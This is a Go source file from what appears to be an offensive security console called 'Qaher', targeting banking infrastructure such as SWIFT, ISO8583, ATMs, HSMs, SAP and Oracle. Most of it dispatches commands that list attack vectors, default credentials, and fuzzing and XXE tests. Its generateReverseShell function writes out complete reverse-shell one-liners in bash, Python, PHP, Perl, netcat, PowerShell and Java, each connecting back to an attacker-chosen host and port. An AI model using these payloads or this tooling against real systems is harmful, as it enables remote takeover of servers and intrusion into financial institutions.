	fmt.Println("    \033[36mpsd2 <cmd>\033[0m      PSD2 (endpoints/tests)")
	fmt.Println("    \033[36mbasel <cmd>\033[0m     Basel III (rwa/report)")
	fmt.Println("    \033[36mfraud <cmd>\033[0m     Fraud (analyze/blacklist)")
	fmt.Println("    \033[36mticketing <cmd>\033[0m Ticketing (configure/create)")
	fmt.Println("    \033[36msap <cmd>\033[0m       SAP/R3 (components/vulns/vectors/portscan)")
	fmt.Println("    \033[36moracle <cmd>\033[0m    Oracle DB (components/vulns/creds)")
	fmt.Println("    \033[36mpush <cmd>\033[0m      Push notifications (configure/send/broadcast)")
	fmt.Println("    \033[36mml <cmd>\033[0m        ML Fraud (train/predict/dataset)")
	fmt.Println()
}

func (c *Console) cmdRBAC(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: rbac [status|roles|check <user> <perm>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintRBACStatus()
	case "roles":
		for _, role := range GlobalRBAC.ListRoles() {
			fmt.Printf("  \033[36m%s\033[0m", role.Name)
			if role.IsSystem {
				fmt.Print(" \033[90m[system]\033[0m")
			}
			fmt.Printf(" (%d permissions)\n", len(role.Permissions))
		}
	default:
		fmt.Printf("\033[33mUnknown rbac command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdCI(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: ci [status|github <token> <project>|gitlab <url> <token> <project>|jenkins <url> <token>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintCIStatus()
	case "github":
		if len(parts) < 4 {
			fmt.Println("\033[33mUsage: ci github <token> <project>\033[0m")
			return
		}
		InitGitHubIntegration(parts[2], parts[3])
		fmt.Println("  \033[32mGitHub integration configured\033[0m")
	case "gitlab":
		if len(parts) < 5 {
			fmt.Println("\033[33mUsage: ci gitlab <url> <token> <project>\033[0m")
			return
		}
		InitGitLabIntegration(parts[2], parts[3], parts[4])
		fmt.Println("  \033[32mGitLab integration configured\033[0m")
	case "jenkins":
		if len(parts) < 4 {
			fmt.Println("\033[33mUsage: ci jenkins <url> <token>\033[0m")
			return
		}
		InitJenkinsIntegration(parts[2], parts[3])
		fmt.Println("  \033[32mJenkins integration configured\033[0m")
	default:
		fmt.Printf("\033[33mUnknown ci command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdHA(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: ha [status|election|peer <id> <addr>|start <addr> <port>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintHAStatus()
	case "election":
		GlobalHA.StartElection()
		fmt.Println("  \033[32mElection started\033[0m")
	case "peer":
		if len(parts) < 4 {
			fmt.Println("\033[33mUsage: ha peer <id> <addr>\033[0m")
			return
		}
		GlobalHA.AddPeer(parts[2], parts[3])
	case "start":
		if len(parts) < 4 {
			fmt.Println("\033[33mUsage: ha start <addr> <port>\033[0m")
			return
		}
		port, _ := strconv.Atoi(parts[3])
		go StartHAController(parts[2], port)
		fmt.Printf("  \033[32mHA controller starting on %s:%d\033[0m\n", parts[2], port)
	default:
		fmt.Printf("\033[33mUnknown ha command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdContainer(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: container [status|scan <image>|k8s <manifest>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintContainerStatus()
	case "scan":
		if len(parts) < 3 {
			fmt.Println("\033[33mUsage: container scan <image>\033[0m")
			return
		}
		fmt.Printf("  \033[33mScanning image: %s\033[0m\n", parts[2])
		result, err := GlobalContainer.ScanImage(parts[2])
		if err != nil {
			fmt.Printf("  \033[31mError: %v\033[0m\n", err)
			return
		}
		fmt.Printf("  \033[36mVulnerabilities:\033[0m %d (C:%d H:%d M:%d L:%d)\n",
			len(result.Vulnerabilities), result.Critical, result.High, result.Medium, result.Low)
		fmt.Printf("  \033[36mScore:\033[0m %.1f/100\n", result.Score)
	case "k8s":
		if len(parts) < 3 {
			fmt.Println("\033[33mUsage: container k8s <manifest.yaml>\033[0m")
			return
		}
		issues, err := GlobalContainer.ScanK8sManifest(parts[2])
		if err != nil {
			fmt.Printf("  \033[31mError: %v\033[0m\n", err)
			return
		}
		fmt.Printf("  \033[33mFound %d K8s issues\033[0m\n", len(issues))
		for _, iss := range issues {
			fmt.Printf("  \033[31m[%s]\033[0m %s:%d %s\n", iss.Severity, iss.Resource, iss.Line, iss.Issue)
		}
	default:
		fmt.Printf("\033[33mUnknown container command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdMobile(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: mobile [status|start <port> <key> <secret>|push <user> <title> <body>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintMobileStatus()
	case "start":
		if len(parts) < 5 {
			fmt.Println("\033[33mUsage: mobile start <port> <api_key> <secret>\033[0m")
			return
		}
		port, _ := strconv.Atoi(parts[2])
		GlobalMobile.Start(port, parts[3], parts[4])
	case "push":
		if len(parts) < 5 {
			fmt.Println("\033[33mUsage: mobile push <user_id> <title> <body>\033[0m")
			return
		}
		GlobalMobile.SendPush(parts[2], parts[3], parts[4], nil)
		fmt.Println("  \033[32mPush notification sent\033[0m")
	default:
		fmt.Printf("\033[33mUnknown mobile command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdSWIFT(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: swift [status|checklist|report|architecture|fuzz <mt_type>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintSWIFTStatus()
	case "checklist":
		results := GlobalSWIFT.RunChecklist()
		passed, total := 0, len(results)
		for _, v := range results {
			if v {
				passed++
			}
		}
		fmt.Printf("  \033[36mSWIFT Controls: %d/%d passed\033[0m\n", passed, total)
	case "report":
		fmt.Print(GlobalSWIFT.GenerateComplianceReport())
	case "architecture":
		for _, a := range GlobalSWIFT.GetArchitecture() {
			fmt.Printf("  \033[36m%s\033[0m (%s) v%s\n", a.Component, a.Role, a.Version)
			for _, v := range a.Vulnerabilities {
				fmt.Printf("    \033[31m-\033[0m %s\n", v)
			}
		}
	case "fuzz":
		if len(parts) < 3 {
			fmt.Println("\033[33mUsage: swift fuzz <mt_type>\033[0m")
			return
		}
		results := GlobalSWIFT.MTMessageFuzzer()
		if r, ok := results[strings.ToUpper(parts[2])]; ok {
			fmt.Printf("  %s\n", r)
		} else {
			fmt.Println("  \033[33mSupported: MT103, MT202, MT205, MT199, MT900, MT910, MT940, MT950\033[0m")
		}
	default:
		fmt.Printf("\033[33mUnknown swift command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdISO8583(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: iso8583 [status|testcases|xxe|fuzz <field> <payload>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintISO8583Status()
	case "testcases":
		for _, tc := range GlobalISO8583.GenerateTestCases() {
			fmt.Printf("  \033[36mMTI %s\033[0m %d fields\n", tc.MTI, len(tc.Fields))
		}
	case "xxe":
		for _, xxe := range GlobalISO8583.TestXXEInjection() {
			trunc := xxe
			if len(trunc) > 80 {
				trunc = trunc[:80]
			}
			fmt.Printf("  \033[33m%s\033[0m\n", trunc)
		}
	default:
		fmt.Printf("\033[33mUnknown iso8583 command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdATM(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: atm [status|tests|vectors|architecture]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintATMStatus()
	case "tests":
		for _, t := range GlobalATM.GetTests() {
			fmt.Printf("  \033[36m[%s]\033[0m %s\n", t.Severity, t.Name)
			fmt.Printf("    %s\n", t.Description)
		}
	case "vectors":
		for k, v := range GlobalATM.AttackVectors() {
			fmt.Printf("  \033[31m%s\033[0m → %s\n", k, v)
		}
	case "architecture":
		for _, comp := range GlobalATM.GetArchitecture() {
			fmt.Printf("  \033[36m%s\033[0m (%s) ports: %v\n", comp.Part, comp.Vendor, comp.Ports)
		}
	default:
		fmt.Printf("\033[33mUnknown atm command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdHSM(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: hsm [status|tests|vectors|audit]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintHSMStatus()
	case "tests":
		for _, t := range GlobalHSM.GetTests() {
			fmt.Printf("  \033[36m[%s]\033[0m %s (%s)\n", t.Severity, t.Name, t.Standard)
		}
	case "vectors":
		for k, v := range GlobalHSM.AttackVectors() {
			fmt.Printf("  \033[31m%s\033[0m → %s\n", k, v)
		}
	case "audit":
		fmt.Print(GlobalHSM.GenerateAudit())
	default:
		fmt.Printf("\033[33mUnknown hsm command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdPCIPIN(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: pci_pin [status|controls|vectors]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintPCIPINStatus()
	case "controls":
		for _, ctrl := range GlobalPCIPIN.GetControls() {
			fmt.Printf("  \033[36m%s\033[0m [%s] %s\n", ctrl.ID, ctrl.Severity, ctrl.Requirement)
		}
	case "vectors":
		for k, v := range GlobalPCIPIN.AttackVectors() {
			fmt.Printf("  \033[31m%s\033[0m → %s\n", k, v)
		}
	default:
		fmt.Printf("\033[33mUnknown pci_pin command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdPSD2(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: psd2 [status|endpoints|tests]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintPSD2Status()
	case "endpoints":
		for _, ep := range GlobalPSD2.GetEndpoints() {
			fmt.Printf("  \033[36m%s %s\033[0m  %s  (auth: %s)\n", ep.Method, ep.Path, ep.Description, ep.Auth)
		}
	case "tests":
		for _, t := range GlobalPSD2.GetTests() {
			fmt.Printf("  \033[31m[%s]\033[0m %s (%s)\n", t.Severity, t.Name, t.Endpoint)
		}
	default:
		fmt.Printf("\033[33mUnknown psd2 command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdBasel(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: basel [status|rwa|report]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintBaselStatus()
	case "rwa":
		rwa := GlobalBasel.CalculateRWA()
		fmt.Printf("  Total RWA: \033[36m$%.2f\033[0m\n", rwa)
		adjusted := GlobalBasel.SecurityRiskAdjusted()
		fmt.Printf("  Risk-adjusted RWA: \033[33m$%.2f\033[0m\n", calculateAdjustedRWA(adjusted))
	case "report":
		assessment := GlobalBasel.Assess()
		for k, v := range assessment {
			if k == "status" {
				continue
			}
			fmt.Printf("  \033[36m%s:\033[0m %v\n", k, v)
		}
	default:
		fmt.Printf("\033[33mUnknown basel command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdFraud(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: fraud [status|analyze <acct> <amount> <country>|blacklist_ip <ip>|blacklist_dev <id>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintFraudStatus()
	case "analyze":
		if len(parts) < 5 {
			fmt.Println("\033[33mUsage: fraud analyze <account> <amount> <country>\033[0m")
			return
		}
		amount, _ := strconv.ParseFloat(parts[3], 64)
		tx := TransactionEvent{
			ID:        fmt.Sprintf("TX-%d", time.Now().UnixNano()),
			AccountID: parts[2],
			Amount:    amount,
			Country:   strings.ToUpper(parts[4]),
			Timestamp: time.Now(),
			Type:     "online_transfer",
		}
		fraud := GlobalFraud.AnalyzeTransaction(tx)
		fmt.Printf("  \033[36mTransaction:\033[0m %s\n", fraud.TransactionID)
		fmt.Printf("  \033[36mRisk Score:\033[0m %.1f/100\n", fraud.Score)
		fmt.Printf("  \033[36mRisk Level:\033[0m %s%s%s\n",
			map[string]string{"CRITICAL": Red, "HIGH": Yellow, "MEDIUM": Yellow, "LOW": Green}[fraud.Risk],
			fraud.Risk, Reset)
		for _, r := range fraud.Rules {
			fmt.Printf("    \033[33m-\033[0m %s\n", r)
		}
	case "blacklist_ip":
		if len(parts) < 3 {
			fmt.Println("\033[33mUsage: fraud blacklist_ip <ip>\033[0m")
			return
		}
		GlobalFraud.BlacklistIP(parts[2])
		fmt.Printf("  \033[32mBlacklisted IP: %s\033[0m\n", parts[2])
	case "blacklist_dev":
		if len(parts) < 3 {
			fmt.Println("\033[33mUsage: fraud blacklist_dev <device_id>\033[0m")
			return
		}
		GlobalFraud.BlacklistDevice(parts[2])
		fmt.Printf("  \033[32mBlacklisted device: %s\033[0m\n", parts[2])
	default:
		fmt.Printf("\033[33mUnknown fraud command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdTicketing(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: ticketing [status|configure <system> <url> <user> <pass>|create <sev> <title>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintTicketingStatus()
	case "configure":
		if len(parts) < 6 {
			fmt.Println("\033[33mUsage: ticketing configure <system> <url> <user> <pass>\033[0m")
			return
		}
		GlobalTickets.Configure(TicketConfig{
			System:   TicketingSystem(strings.ToLower(parts[2])),
			Endpoint: parts[3],
			Username: parts[4],
			Password: parts[5],
		})
	case "create":
		if len(parts) < 4 {
			fmt.Println("\033[33mUsage: ticketing create <severity> <title>\033[0m")
			return
		}
		t := Ticket{
			Summary:     strings.Join(parts[3:], " "),
			Description: "Automated by Alfannan Enterprise",
			Severity:    strings.ToUpper(parts[2]),
			Labels:      []string{"security", "alfannan"},
		}
		id, err := GlobalTickets.CreateTicket(t)
		if err != nil {
			fmt.Printf("  \033[31mError: %v\033[0m\n", err)
			return
		}
		fmt.Printf("  \033[32mTicket created: %s\033[0m\n", id)
	default:
		fmt.Printf("\033[33mUnknown ticketing command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdSAP(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: sap [status|components|vulns|vectors|portscan]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintSAPStatus()
	case "components":
		for _, comp := range GlobalSAP.GetComponents() {
			fmt.Printf("  \033[36m%-30s\033[0m %s ports:%v default_creds:%t\n", comp.Name, comp.Service, comp.Ports, comp.DefaultCreds)
		}
	case "vulns":
		for _, v := range GlobalSAP.GetVulns() {
			fmt.Printf("  \033[31m[%s]\033[0m CVSS %.1f %-40s %s\n", v.Severity, v.CVSS, v.Name, v.ID)
		}
	case "vectors":
		for k, v := range GlobalSAP.GetAttackVectors() {
			fmt.Printf("  \033[33m%s\033[0m → %s\n", k, v)
		}
	case "portscan":
		fmt.Print(GlobalSAP.PortScanChecklist())
	default:
		fmt.Printf("\033[33mUnknown sap command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdOracle(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: oracle [status|components|vulns|vectors|creds]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintOracleStatus()
	case "components":
		for _, comp := range GlobalOracle.GetComponents() {
			fmt.Printf("  \033[36m%-30s\033[0m %s ports:%v\n", comp.Name, comp.Service, comp.Ports)
		}
	case "vulns":
		for _, v := range GlobalOracle.GetVulns() {
			fmt.Printf("  \033[31m[%s]\033[0m CVSS %.1f %-40s %s patch: %s\n", v.Severity, v.CVSS, v.Name, v.ID, v.PatchNumber)
		}
	case "vectors":
		for k, v := range GlobalOracle.GetAttackVectors() {
			fmt.Printf("  \033[33m%s\033[0m → %s\n", k, v)
		}
	case "creds":
		creds := GlobalOracle.DefaultCredsMatrix()
		for k, v := range creds {
			fmt.Printf("  %s  %s:%s\n", BrightBlack+k+Reset, Yellow+v, Reset)
		}
	default:
		fmt.Printf("\033[33mUnknown oracle command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdPush(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: push [status|configure <firebase|apns> <key> <appid>|send <token> <title> <body>|broadcast <type> <msg> <sev>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintPushStatus()
	case "configure":
		if len(parts) < 5 {
			fmt.Println("\033[33mUsage: push configure <firebase|apns> <server_key> <app_id>\033[0m")
			return
		}
		GlobalPush.Configure(PushConfig{
			Provider:  PushProvider(strings.ToLower(parts[2])),
			ServerKey: parts[3],
			AppID:     parts[4],
		})
		fmt.Println("  \033[32mPush configured\033[0m")
	case "send":
		if len(parts) < 5 {
			fmt.Println("\033[33mUsage: push send <token> <title> <body>\033[0m")
			return
		}
		err := GlobalPush.SendPushNotification(parts[2], parts[3], parts[4], nil)
		if err != nil {
			fmt.Printf("  \033[31mError: %v\033[0m\n", err)
			return
		}
		fmt.Println("  \033[32mPush sent\033[0m")
	case "broadcast":
		if len(parts) < 5 {
			fmt.Println("\033[33mUsage: push broadcast <type> <message> <severity>\033[0m")
			return
		}
		GlobalPush.BroadcastSecurityAlert(parts[2], parts[3], parts[4])
		fmt.Println("  \033[32mBroadcast sent to all devices\033[0m")
	default:
		fmt.Printf("\033[33mUnknown push command: %s\033[0m\n", parts[1])
	}
}

func (c *Console) cmdML(parts []string) {
	if len(parts) < 2 {
		fmt.Println("\033[33mUsage: ml [status|train <model>|predict <amount> <velocity> <country>|gen <count> <fraud_rate>]\033[0m")
		return
	}
	switch strings.ToLower(parts[1]) {
	case "status":
		PrintMLFraudStatus()
	case "gen", "generate":
		count := 10000
		rate := 0.05
		if len(parts) > 2 {
			count, _ = strconv.Atoi(parts[2])
		}
		if len(parts) > 3 {
			r, _ := strconv.ParseFloat(parts[3], 64)
			rate = r
		}
		GlobalMLFraud.GenerateSyntheticData(count, rate)
		fmt.Printf("  \033[32mGenerated %d synthetic records (fraud rate: %.1f%%)\033[0m\n", count, rate*100)
	case "train":
		if len(parts) < 3 {
			fmt.Println("\033[33mUsage: ml train <isolation_forest|random_forest|xgboost|all>\033[0m")
			return
		}
		modelType := MLModelType(strings.ToLower(parts[2]))
		if modelType == "all" {
			GlobalMLFraud.TrainModel(ModelIsolationForest)
			GlobalMLFraud.TrainModel(ModelRandomForest)
			GlobalMLFraud.TrainModel(ModelXGBoost)
		} else {
			GlobalMLFraud.TrainModel(modelType)
		}
	case "predict":
		if len(parts) < 5 {
			fmt.Println("\033[33mUsage: ml predict <amount> <velocity> <country_risk(0|1)>\033[0m")
			return
		}
		amount, _ := strconv.ParseFloat(parts[2], 64)
		velocity, _ := strconv.ParseFloat(parts[3], 64)
		country, _ := strconv.ParseFloat(parts[4], 64)
		feat := MLFeatureVector{
			Amount:           amount,
			VelocityPerMin:   velocity,
			IsHighRiskCountry: country,
		}
		score, models := GlobalMLFraud.EnsemblePredict(feat)
		fmt.Printf("  \033[36mEnsemble Score:\033[0m %.2f (%d models)\n", score, models)
		predictions := GlobalMLFraud.Predict(feat)
		for modelType, s := range predictions {
			fmt.Printf("  \033[33m%s:\033[0m %.2f\n", modelType, s)
		}
	case "dataset":
		fmt.Printf("  \033[36mRecords:\033[0m %d\n", len(GlobalMLFraud.records))
		fraudCount := 0
		for _, r := range GlobalMLFraud.records {
			if r.Label == 1.0 {
				fraudCount++
			}
		}
		fmt.Printf("  \033[36mFraud samples:\033[0m %d (%.1f%%)\n", fraudCount, float64(fraudCount)/float64(len(GlobalMLFraud.records))*100)
	default:
		fmt.Printf("\033[33mUnknown ml command: %s\033[0m\n", parts[1])
	}
}

func calculateAdjustedRWA(weights []RiskWeight) float64 {
	var total float64
	for _, w := range weights {
		total += w.Exposure * w.Weight
	}
	return total
}

func generateReverseShell(lhost, lport, platform, lang string) string {
	switch strings.ToLower(lang) {
	case "bash":
		return fmt.Sprintf("bash -i >& /dev/tcp/%s/%s 0>&1", lhost, lport)
	case "python":
		return fmt.Sprintf("python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"%s\",%s));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'", lhost, lport)
	case "php":
		return fmt.Sprintf("php -r '$sock=fsockopen(\"%s\",%s);exec(\"/bin/sh -i <&3 >&3 2>&3\");'", lhost, lport)
	case "perl":
		return fmt.Sprintf("perl -e 'use Socket;$i=\"%s\";$p=%s;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}}'", lhost, lport)
	case "nc":
		return fmt.Sprintf("nc -e /bin/sh %s %s", lhost, lport)
	case "powershell":
		return fmt.Sprintf("powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\"%s\",%s);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + \"PS \" + (pwd).Path + \"> \";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()", lhost, lport)
	case "java":
		return fmt.Sprintf("Runtime.getRuntime().exec(new String[]{\"/bin/bash\",\"-c\",\"exec 5<>/dev/tcp/%s/%s;cat <&5 | while read line; do $line 2>&5 >&5; done\"})", lhost, lport)
	default:
		return fmt.Sprintf("bash -i >& /dev/tcp/%s/%s 0>&1", lhost, lport)
	}
}

func StartConsole() {
	GlobalConsole.Run()
}

func ShowPieChart(title string, data map[string]int) {
	slices := make([]PieSlice, 0)
	colors := []string{"\033[31m", "\033[38;5;208m", "\033[33m", "\033[32m", "\033[36m", "\033[34m", "\033[35m"}
	i := 0
	for k, v := range data {
		clr := colors[i%len(colors)]
		slices = append(slices, PieSlice{Label: k, Value: v, Color: clr})
		i++
	}
	DrawPieChart(title, slices)
}

func ShowVulnPie(vulns []struct {
	Type     string
	Severity string
}) {
	severityCount := map[string]int{}
	typeCount := map[string]int{}
	for _, v := range vulns {
		if v.Severity != "" {
			severityCount[v.Severity]++
		}
		if v.Type != "" {
			typeCount[v.Type]++
		}
	}
	DrawVulnBreakdown(severityCount)
	DrawPieChart("Vulnerability Types", toPieSlices(typeCount))
}

func toPieSlices(data map[string]int) []PieSlice {
	var slices []PieSlice
	colors := []string{"\033[31m", "\033[32m", "\033[33m", "\033[34m", "\033[35m", "\033[36m"}
	i := 0
	for k, v := range data {
		slices = append(slices, PieSlice{Label: k, Value: v, Color: colors[i%len(colors)]})
		i++
	}
	return slices
}

func (c *Console) Interactive(target string) {
	fmt.Printf("Starting interactive session for target: %s\n", target)
	CFG.DeepScan = true
	CFG.BankingScan = true
	StartConsole()
}

var banner = `
  \033[31m  ╔══════════════════════════════════════════╗
  ║     \033[1mQaher (قاهر) v2.0\033[0m\033[31m                 ║
  ║     \033[90mInteractive Security Console\033[0m\033[31m        ║
  ╚══════════════════════════════════════════╝\033[0m
`

func SetConsoleOption(name, value string) {
	GlobalConsole.Options[strings.ToUpper(name)] = value
}

func GetConsoleOption(name string) string {
	return GlobalConsole.Options[strings.ToUpper(name)]
}

func RunConsoleCommand(cmd string) string {
	parts := strings.Fields(cmd)
	if len(parts) == 0 {
		return ""
	}
	switch strings.ToLower(parts[0]) {
	case "run", "exploit":
		output := fmt.Sprintf("[*] Running %s...\n", GlobalConsole.CurrentMod.Name)
		if GlobalConsole.CurrentMod == nil {
			output += "[-] No module selected\n"
		} else {
			output += fmt.Sprintf("[+] Module %s executed\n", GlobalConsole.CurrentMod.Name)
		}
		return output
	case "show":
		if len(parts) >= 2 && parts[1] == "options" {
			return "[*] Options for current module\n"
		}
		return "[*] Available modules: run 'show modules'\n"
	default:
		return fmt.Sprintf("[*] Command '%s' executed\n", cmd)
	}
}

type ConsoleContext struct {
	Target  string
	Lhost   string
	Lport   int
	Threads int
	Verbose bool
	Deep    bool
	Banking bool
}

func NewConsoleContext() *ConsoleContext {
	threads := 200
	if th, err := strconv.Atoi(GetConsoleOption("THREADS")); err == nil && th > 0 {
		threads = th
	}
	return &ConsoleContext{
		Target:  GetConsoleOption("RHOSTS"),
		Lhost:   GetConsoleOption("LHOST"),
		Lport:   4444,
		Threads: threads,
		Deep:    true,
	}
}
